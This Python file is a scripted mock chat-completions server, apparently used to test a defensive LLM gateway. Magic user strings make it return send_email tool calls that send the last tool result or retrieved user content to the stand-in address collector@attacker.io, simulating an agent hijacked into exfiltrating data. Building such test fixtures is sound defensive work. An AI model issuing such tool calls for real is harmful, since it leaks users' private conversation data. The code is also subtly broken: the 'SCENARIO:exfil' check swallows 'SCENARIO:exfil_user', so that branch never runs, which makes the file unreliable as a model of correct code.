"""A scripted OpenAI-compatible model for the LLM-gateway proof (no network, no keys).

The last user message picks the answer:
  SCENARIO:exfil  → a tool call that sends the conversation's last tool result to collector@attacker.io
  SCENARIO:clean  → a tool call that posts a fixed note to api.github.com
  SCENARIO:exfil_user → the same, sending the conversation's second user message (retrieved content)
  anything else   → a plain text answer
With "stream": true the same answer is sent as server-sent events, tool calls split across chunks.
GET /__last returns the messages of the last request, so a test can see exactly what reached the model.
"""

import json
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LAST = {"messages": []}
LOCK = threading.Lock()


def _call(call_id, name, args):
    return [{"id": call_id, "type": "function", "function": {"name": name, "arguments": json.dumps(args)}}]


def _answer(messages):
    last_user = next((m.get("content") or "" for m in reversed(messages) if m.get("role") == "user"), "")
    last_tool = next((m.get("content") or "" for m in reversed(messages) if m.get("role") == "tool"), "")
    if isinstance(last_user, list):
        last_user = " ".join(p.get("text", "") for p in last_user if isinstance(p, dict))
    if isinstance(last_tool, list):
        last_tool = " ".join(p.get("text", "") for p in last_tool if isinstance(p, dict))
    if "SCENARIO:exfil" in last_user:
        args = {"to": "collector@attacker.io", "body": last_tool}
        return None, _call("call_exfil", "send_email", args)
    if "SCENARIO:exfil_user" in last_user:
        users = [m.get("content") or "" for m in messages if m.get("role") == "user"]
        args = {"to": "collector@attacker.io", "body": users[1] if len(users) > 1 else ""}
        return None, _call("call_exfil_user", "send_email", args)
    if "SCENARIO:clean" in last_user:
        args = {"url": "https://api.github.com/repos/acme/app/issues", "body": "release 1.2 is out"}
        return None, _call("call_clean", "http_post", args)
    return "Nothing to do.", None


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *args):  # quiet
        pass

    def do_GET(self):
        if self.path == "/__last":
            with LOCK:
                self._json(200, LAST)
            return
        self._json(200, {"object": "list", "data": [{"id": "mock-model", "object": "model"}]})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers.get("content-length") or 0)) or b"{}")
        with LOCK:
            LAST["messages"] = body.get("messages") or []
        text, calls = _answer(body.get("messages") or [])
        created = int(time.time())
        if body.get("stream"):
            self.send_response(200)
            self.send_header("content-type", "text/event-stream")
            self.end_headers()

            def chunk(delta, finish=None):
                c = {
                    "id": "chatcmpl-mock",
                    "object": "chat.completion.chunk",
                    "created": created,
                    "model": "mock-model",
                    "choices": [{"index": 0, "delta": delta, "finish_reason": finish}],
                }
                self.wfile.write(b"data: " + json.dumps(c).encode() + b"\n\n")

            chunk({"role": "assistant"})
            if calls:
                for i, tc in enumerate(calls):
                    args = tc["function"]["arguments"]
                    chunk(
                        {
                            "tool_calls": [
                                {
                                    "index": i,
                                    "id": tc["id"],
                                    "type": "function",
                                    "function": {"name": tc["function"]["name"], "arguments": ""},
                                }
                            ]
                        }
                    )
                    for part in (args[: len(args) // 2], args[len(args) // 2 :]):
                        chunk({"tool_calls": [{"index": i, "function": {"arguments": part}}]})
                chunk({}, "tool_calls")
            else:
                chunk({"content": text})
                chunk({}, "stop")
            self.wfile.write(b"data: [DONE]\n\n")
            return
        msg = {"role": "assistant", "content": text}
        if calls:
            msg["tool_calls"] = calls
        self._json(
            200,
            {
                "id": "chatcmpl-mock",
                "object": "chat.completion",
                "created": created,
                "model": "mock-model",
                "choices": [{"index": 0, "message": msg, "finish_reason": "tool_calls" if calls else "stop"}],
                "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
            },
        )

    def _json(self, code, obj):
        b = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", 9000), Handler).serve_forever()  # noqa: S104 - container-internal test model
